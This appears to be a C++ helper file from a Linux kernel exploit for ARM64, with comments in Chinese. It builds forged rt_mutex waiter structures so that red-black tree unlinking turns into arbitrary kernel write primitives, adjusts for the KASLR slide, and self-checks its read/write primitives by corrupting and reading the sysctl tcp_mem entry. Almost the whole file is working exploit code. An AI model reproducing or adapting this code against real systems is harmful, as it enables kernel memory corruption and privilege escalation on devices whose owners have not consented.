#include "tools.h"
#include <chrono>
#include <cstring>
#include <thread>
#include <unistd.h>
#include <fcntl.h>
#include <sys/stat.h>
#include <fstream>
#include <sstream>
#include "const.h"
#include "prim/prim.h"
#include "sys/syscall.h"
using std::cout, std::dec, std::endl, std::hex;
unsigned long rdcntfrq() {
    unsigned long v;
    asm volatile("mrs %0, cntfrq_el0" : "=r"(v));
    return v;
}

unsigned long rdcnt() {
    unsigned long v;
    asm volatile("mrs %0, cntvct_el0" : "=r"(v));
    return v;
}

void pstr(const char *s) {
    write(1, s, strlen(s));
}

long my_tid() {
    return syscall(__NR_gettid);
}

void mysleep(int ms) {
    std::this_thread::sleep_for(std::chrono::milliseconds(ms));
}

void ptime() {
    struct stat sb{};
    if (stat("/proc/self/exe", &sb) != 0) return;
    tm t{};
    localtime_r(&sb.st_mtime, &t);
    printf("文件时间(GMT+8)：%02d:%02d\n", t.tm_hour+8, t.tm_min);
}

void selfCheck() {
    Print print("自校验");
    Prim::getInstance().write_rt(LINK_TCPMEM_DATA + slide, LINK_SYSCTL_TCP_MEM + slide, 0);//触发0号寄生写
    std::vector<unsigned long> data;
    Prim::getInstance().read_rt(LINK_SYSCTL_TCP_MEM + slide, data, 2, 1);//触发1号寄生写
    if (data.size() != 2) {
        print("读原语长度异常=", data.size());
        exit(1);
    }
    //寄生写期望值
    unsigned long d0 = (LINK_TCPMEM_DATA + slide - 8) | 1;
    unsigned long d1 = LINK_TCPMEM_DATA + slide;
    if (data[0] == d0) print("0号布局自校验通过");
    else {
        print("0号布局自校验不通过：data[0] = ", data[0]);
        exit(1);
    }
    if (data[1] == d1) print("1号布局自校验通过");
    else {
        print("1号布局自校验不通过：data[1] = ", data[1]);
        exit(1);
    }
    Prim::getInstance().write_rt(LINK_SYSCTL_TCP_MEM + slide, 0, 2);//触发2号写原语
    Prim::getInstance().read_rt(LINK_SYSCTL_TCP_MEM + slide, data, 2, 1);//内部实现：上次读过该地址+布局相同。不再触发写原语
    if (data[0] == 0) print("2号布局自校验通过");
    else {
        print ("2号布局自校验不通过：data[0] = ", data[0]);
        exit(1);
    }
}

void update_waiter_layout() {
    // *VICTIM = PAYLOAD, *PAYLOAD = (VICTIM - 8) | 1
    waiter_layout[0] = {
        (VICTIM - 8) | 1,        // tree_entry.__rb_parent_color
        PAYLOAD,   // rb_right
        0,         // rb_left = 0 ⇒ __rb_erase_augmented 的「Case 1: !tmp」分支
        0, 0, 0,   // pi_tree_entry（未用）
        INIT_TASK, // task（init_task，state=0 ⇒ wake_up_process 早退）
        LOCK,      // lock → 伪 rt_mutex
        0,          // @0x40/@0x44 vendor 字段（major/flags，实测 0x58 布局）
        130,       // prio（@0x48）
        0          // deadline（@0x50）
    };
    // *VICTIM = PAYLOAD, *(PAYLOAD + 8) = VICTIM
    waiter_layout[1] = {
        PAYLOAD,
        0,
        VICTIM,
        0, 0, 0,
        INIT_TASK,
        LOCK,
        0, 130, 0
    };
    // *VICTIM = 0
    waiter_layout[2] = {
        VICTIM - 8,
        0,
        0,
        0, 0, 0,
        INIT_TASK,
        LOCK,
        0, 130, 0
    };
    // 诊断用：把 task/lock 填成野指针。伪 waiter 一旦被内核消费，必然 oops，
    // 用来确认「涂栈是否真的落在 waiter 上」（与 slide 无关）。
    if (getenv("POISON")) {
        for (auto &l: waiter_layout) {
            l[6] = 0xdeadbeefdeadbeefUL;
            l[7] = 0xdeadbeefdeadbeefUL;
        }
    }
}

std::string ultohex(unsigned long v, bool showbase) {
    std::ostringstream os;
    if (showbase) os << "0x";
    os << std::hex << v << dec;
    return os.str();
}

unsigned long read_1_rt(unsigned long addr) {
    std::vector<unsigned long> data;
    Prim::getInstance().read_rt(addr, data, 1, 1);
    return data[0];
}

void write_1_rt(unsigned long addr, unsigned long val) {
    Prim::getInstance().write_rt(addr, val, 1);
}

std::vector<unsigned long> get_api(unsigned long n) {
    //警告：内存不一定够用，n别设太大了
    using std::cout, std::endl, std::hex, std::string, std::vector;
    Print print("GetAPI");
    string path = "/proc/sys/net/ipv4/tcp_mem";
    std::ifstream ifs(path);
    vector<unsigned long> v;
    v.reserve(n);
    for (int i = 0; i < n; ++i) {
        string buf;
        if (std::getline(ifs, buf, '\t')) {
            v.push_back(stoul(buf));
        }
        else {
            print("getline出错：",strerror(errno));
            exit(1);
        }
    }
    if (v.empty()) {
        print("接口数据为空");
        exit(1);
    }
    else return v;
}